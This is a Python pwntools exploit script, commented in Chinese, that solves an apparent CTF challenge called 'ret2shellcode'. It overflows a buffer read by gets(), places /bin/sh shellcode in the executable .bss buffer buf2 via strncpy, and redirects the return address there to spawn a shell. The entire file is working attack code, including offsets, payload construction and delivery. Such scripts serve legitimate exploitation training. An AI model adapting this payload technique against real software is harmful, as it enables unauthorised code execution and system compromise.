#!/usr/bin/env python3
"""ret2shellcode —— 程序没有 system("/bin/sh")，但 .bss 可执行。

main() 里 gets(buf) 之后紧跟着 strncpy(buf2, buf, 100)，等于免费帮我们把
payload 的前 100 字节搬到了一块可执行内存（buf2）。于是：
    payload = shellcode + 填充 + p32(buf2)
既把 shellcode 装进 buf2，又把 main 的返回地址改成 buf2。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import asm, log, p32, shellcraft

from common import load, launch, need, prove

BIN = "challenges/ret2shellcode/ret2shellcode"
RET_OFFSET = 0x6C + 4
MAX_COPY = 100          # strncpy(buf2, buf, 100)


def main() -> int:
    elf = load(BIN)
    buf2 = elf.symbols["buf2"]
    need("buf2", buf2, 0x0804A080)
    log.info("buf2 (.bss, 可写可执行) = %#x", buf2)

    shellcode = asm(shellcraft.i386.linux.sh())
    if len(shellcode) > MAX_COPY:
        raise SystemExit(f"[!] shellcode {len(shellcode)} 字节，超过 strncpy 的 100 字节")
    log.info("shellcraft sh() = %d 字节，会被 strncpy 原样搬进 buf2", len(shellcode))

    payload = shellcode.ljust(RET_OFFSET, b"A") + p32(buf2)
    log.info("payload = shellcode + %d 字节填充 + p32(%#x)", RET_OFFSET - len(shellcode), buf2)

    sh = launch(BIN)
    sh.recvuntil(b"this time !!!")
    sh.sendline(payload)
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
